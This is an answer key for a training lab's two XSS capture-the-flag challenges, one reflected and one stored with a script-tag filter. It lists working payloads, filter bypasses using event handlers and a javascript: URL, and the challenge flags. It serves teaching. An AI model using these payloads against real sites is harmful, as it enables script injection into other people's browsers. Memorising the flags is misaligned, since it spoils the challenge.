# XSS Challenge Solutions

This document contains the complete solutions for both XSS challenges in the lab.

## Easy Challenge - Reflected XSS

### Challenge Description
The easy challenge demonstrates a simple reflected XSS vulnerability where user input is directly reflected back to the browser without any sanitization.

### Solution
The simplest way to execute JavaScript is by injecting a `<script>` tag:

```html
<script>alert('XSS')</script>
```

### How it works
1. The user input is sent to the server via POST request
2. The server reflects the input directly back in the response without sanitization
3. The browser interprets the `<script>` tag and executes the JavaScript
4. The `alert('XSS')` function displays a popup message

### Alternative payloads
```html
<script>alert("XSS")</script>
<script>alert(`XSS`)</script>
<script>alert(1)</script>
```

### Flag
`FLAG{reflected_xss_easy_2024}`

---

## Medium Challenge - Stored XSS with Filtering

### Challenge Description
The medium challenge implements basic filtering that removes `<script>` tags, requiring participants to find alternative ways to execute JavaScript.

### Solution
Since `<script>` tags are filtered, we need to use HTML event handlers instead:

```html
<img src=x onerror=alert('XSS')>
```

### How it works
1. The `<script>` tag filter removes any script tags from the input
2. However, other HTML tags like `<img>` are allowed
3. The `onerror` event handler executes when the image fails to load (due to invalid src="x")
4. This bypasses the script tag filter while still executing JavaScript

### Alternative payloads
```html
<img src=x onerror=alert("XSS")>
<svg onload=alert('XSS')>
<body onload=alert('XSS')>
<iframe src="javascript:alert('XSS')">
<img src=x onmouseover=alert('XSS')>
```

### Bypass techniques demonstrated
- **Event handler injection**: Using `onload`, `onerror`, `onclick`, `onmouseover` events
- **Alternative HTML tags**: `<img>`, `<svg>`, `<body>`, `<iframe>`
- **JavaScript protocol**: `javascript:alert('XSS')`

### Flag
`FLAG{stored_xss_medium_2024}`

---

## Learning Objectives

### Easy Challenge
- Understanding reflected XSS vulnerabilities
- Learning how user input can be directly executed as JavaScript
- Recognizing the importance of input sanitization

### Medium Challenge
- Understanding stored XSS vulnerabilities
- Learning about basic filtering and bypass techniques
- Exploring alternative JavaScript execution methods
- Recognizing that filtering script tags alone is insufficient

### Real-world implications
- XSS vulnerabilities can be used to steal user cookies
- Attackers can redirect users to malicious sites
- Session hijacking is possible through XSS
- Input validation and output encoding are essential security practices
